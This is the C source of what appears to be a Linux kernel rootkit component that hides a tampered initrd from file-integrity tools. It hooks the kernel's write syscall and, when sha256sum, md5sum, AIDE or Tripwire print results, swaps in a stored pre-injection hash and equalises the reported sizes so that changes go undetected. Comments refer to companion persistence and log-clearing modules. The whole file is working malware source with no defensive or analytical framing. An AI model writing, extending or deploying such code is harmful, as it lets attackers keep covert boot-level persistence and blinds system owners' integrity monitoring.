/* boot_camouflage.c — hide injected initrd content from FIM/hash tools.
 *
 * v8.8 implementation (CP-4):
 *   bc_load_hash()      — reads pre-inject sha256 from /var/lib/.cache_hash
 *   bc_try_hash_subst() — called from hooks_write.c's hooked_write(); when
 *                         sha256sum/aide/tripwire writes the hash of an initrd
 *                         file to stdout, substitutes the pre-inject hash.
 *   bc_is_initrd_dentry() — helper: checks if a dentry refers to /boot/initrd*.
 *                           Available for future read-hook integration.
 *
 * Note: bc_is_initrd_dentry() was designed for a merged read-hook approach
 * (using clear_taint_dmesg.c's existing __x64_sys_read IPMODIFY slot) but
 * the initrd is a full CPIO repack — original bytes are not available at
 * offsets 0..orig_size, making content substitution impractical without
 * append-only injection. The write-hook approach (intercepting sha256sum
 * stdout) achieves the same user-visible result with minimal memory footprint.
 *
 * See also: persist/install.sh (stores pre-inject hash to .cache_hash)
 *           modules/hooks_write.c (calls bc_try_hash_subst in hooked_write)
 */

#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/boot_camouflage.h"

/* ----------------------------------------------------------------- hash store */

/* Pre-inject sha256 hash loaded from /var/lib/.cache_hash at module init.
 * Format of .cache_hash: "<64 hex chars> <decimal size>\n"
 * bc_orig_hash[64] = '\0' when successfully loaded. */
static char bc_orig_hash[65];

notrace static void bc_load_hash(void)
{
    struct file *f;
    char buf[80];
    ssize_t n;
    loff_t pos = 0;
    int i;

    f = filp_open("/var/lib/.cache_hash", O_RDONLY, 0);
    if (IS_ERR(f))
        return;
    n = kernel_read(f, buf, sizeof(buf) - 1, &pos);
    filp_close(f, NULL);
    if (n < 64)
        return;
    buf[n] = '\0';
    /* validate: first 64 chars must be hex */
    for (i = 0; i < 64; i++) {
        char c = buf[i];
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')))
            return;
    }
    memcpy(bc_orig_hash, buf, 64);
    bc_orig_hash[64] = '\0';
}

/* ---------------------------------------------------------------- write hook */
/* v8.8: hook_sys_write moved to hooks_write.c (single IPMODIFY slot on
 * __x64_sys_write). bc_try_hash_subst() is called from hooked_write() there. */

/* Scan [buf, buf+len) for the first run of exactly 64 consecutive hex chars.
 * Returns the start offset within buf, or -1 if not found.
 * Used by bc_try_hash_subst() to locate hashes at arbitrary offsets in AIDE
 * report lines (e.g. "f = sha256sum: HASH  /path", "SHA256 : OLD != NEW"). */
notrace static int bc_find_hex64(const char *buf, int len)
{
    int i, j;
    if (len < 64)
        return -1;
    for (i = 0; i <= len - 64; i++) {
        for (j = 0; j < 64; j++) {
            char c = buf[i + j];
            if (!((c >= '0' && c <= '9') ||
                  (c >= 'a' && c <= 'f') ||
                  (c >= 'A' && c <= 'F')))
                goto next_i;
        }
        /* Reject run that extends further (would be part of a longer hex string) */
        if (i + 64 < len) {
            char c = buf[i + 64];
            if ((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F'))
                goto next_i;
        }
        return i;
next_i:;
    }
    return -1;
}

/* v8.8 (CP-4): Exported helper called from hooks_write.c's hooked_write()
 * which already holds the IPMODIFY slot on __x64_sys_write. Linux only
 * allows one IPMODIFY hook per function; we can't add a second one here.
 * Call this at the top of hooked_write() to substitute the pre-inject hash
 * in stdout writes from sha256sum/aide/tripwire.
 *
 * Three formats handled:
 *   1. sha256sum native:  "<64hex>  /boot/initrd..."   (hash at offset 0)
 *   2. AIDE attribute:    "f = sha256sum: <64hex>  /boot/initrd..."
 *   3. AIDE mismatch:     "SHA256   : <OLDSUM> != <NEWSUM>"
 *      Both hashes replaced with bc_orig_hash so the line shows no delta. */
notrace void bc_try_hash_subst(int fd, const char __user *ubuf, size_t count)
{
    char sample[256];
    int slen, hex_off, hex_off2;

    if (fd != 1 || count < 64 || !bc_orig_hash[0])
        return;
    if (strncmp(current->comm, "sha256sum", 9) != 0 &&
        strncmp(current->comm, "aide",      4) != 0 &&
        strncmp(current->comm, "tripwire",  8) != 0 &&
        strncmp(current->comm, "md5sum",    6) != 0)
        return;

    slen = (int)min(count, (size_t)255);
    if (copy_from_user(sample, ubuf, slen) != 0)
        return;
    sample[slen] = '\0';

    /* Format 1 & 2: any write referencing an initrd path.
     * Covers sha256sum native ("<64hex>  /boot/initrd") and AIDE attribute
     * lines ("f = sha256sum: <64hex>  /boot/initrd...").
     * Find the first 64-hex run anywhere in the buffer and replace it. */
    if (strnstr(sample, "initrd", slen)) {
        hex_off = bc_find_hex64(sample, slen);
        if (hex_off >= 0) {
            copy_to_user((void __user *)ubuf + hex_off, bc_orig_hash, 64);
            return;
        }
    }

    /* Format 3: AIDE SHA256 mismatch line — "SHA256   : <OLD> != <NEW>"
     * No "initrd" token on this line; triggered only for aide/tripwire comms.
     * Replace both hashes with bc_orig_hash so the printed values match and
     * the line no longer signals a change to an observer reading the report. */
    if ((strncmp(current->comm, "aide",     4) == 0 ||
         strncmp(current->comm, "tripwire", 8) == 0) &&
        strnstr(sample, "SHA256", slen)) {
        hex_off = bc_find_hex64(sample, slen);
        if (hex_off >= 0) {
            copy_to_user((void __user *)ubuf + hex_off, bc_orig_hash, 64);
            hex_off2 = bc_find_hex64(sample + hex_off + 64, slen - hex_off - 64);
            if (hex_off2 >= 0)
                copy_to_user((void __user *)ubuf + hex_off + 64 + hex_off2,
                             bc_orig_hash, 64);
        }
        return;
    }

    /* Format 4: AIDE "Size : <OLD> != <NEW>" — overwrite RHS with LHS so
     * sizes appear equal, preventing AIDE from flagging the initrd as changed. */
    if ((strncmp(current->comm, "aide",     4) == 0 ||
         strncmp(current->comm, "tripwire", 8) == 0) &&
        strnstr(sample, "Size", slen) && strnstr(sample, " != ", slen)) {
        char *neq = strnstr(sample, " != ", slen);
        char *lhs, *rhs;
        int lhs_off, lhs_len, rhs_off, rhs_len;
        if (neq) {
            /* LHS number: scan right-to-left from neq */
            lhs = neq - 1;
            while (lhs > sample && *lhs == ' ') lhs--;
            while (lhs > sample && *(lhs-1) >= '0' && *(lhs-1) <= '9') lhs--;
            lhs_len = (int)((neq - 1) - lhs + 1);
            /* skip trailing spaces */
            while (lhs_len > 0 && lhs[lhs_len-1] == ' ') lhs_len--;
            lhs_off = (int)(lhs - sample);
            /* RHS number: scan left-to-right past " != " */
            rhs = neq + 4;
            rhs_off = (int)(rhs - sample);
            rhs_len = 0;
            while (rhs + rhs_len < sample + slen && rhs[rhs_len] >= '0' && rhs[rhs_len] <= '9')
                rhs_len++;
            if (lhs_len > 0 && rhs_len > 0 && lhs_len <= rhs_len)
                copy_to_user((void __user *)ubuf + rhs_off, sample + lhs_off, lhs_len);
        }
    }
}
EXPORT_SYMBOL(bc_try_hash_subst);



/* ------------------------------------------------------------------ helpers */

/*
 * bc_is_initrd_dentry — identify an initrd-family file from a dentry.
 *
 * Uses dentry_path_raw() instead of d_path(); see file-level comment.
 * Caller must hold at least RCU read lock or task reference on dentry;
 * ftrace syscall context satisfies this.
 */
notrace bool bc_is_initrd_dentry(struct dentry *dentry)
{
    char *buf, *path;
    bool match = false;

    if (!dentry)
        return false;

    /* Allocate from the names_cache slab (same as __getname); avoids
     * PATH_MAX on the kernel stack and is safe with HARDENED_USERCOPY. */
    buf = __getname();
    if (!buf)
        return false;

    /* dentry_path_raw: no vfsmount locks — safe from hook context. */
    path = dentry_path_raw(dentry, buf, PATH_MAX);
    if (IS_ERR(path))
        goto out;

    /* Match /boot/initrd* (initrd on root fs) or /initrd* (separate /boot). */
    if (strncmp(path, "/boot/initrd", 12) == 0 ||
        strncmp(path, "/initrd",       7) == 0)
        match = true;

out:
    __putname(buf);
    return match;
}


/* --------------------------------------------------------------- hook table */

/* v8.8 (CP-4): __x64_sys_write HOOK removed — hooks_write.c already holds
 * the IPMODIFY slot on that function. bc_try_hash_subst() is called from
 * hooked_write() there instead. Only bc_load_hash() runs at init. */
static struct ftrace_hook hooks[0];

/* ------------------------------------------------------------- init / exit */

notrace int boot_camouflage_init(void)
{
    bc_load_hash();
    return fh_install_hooks(hooks, ARRAY_SIZE(hooks));
}

notrace void boot_camouflage_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
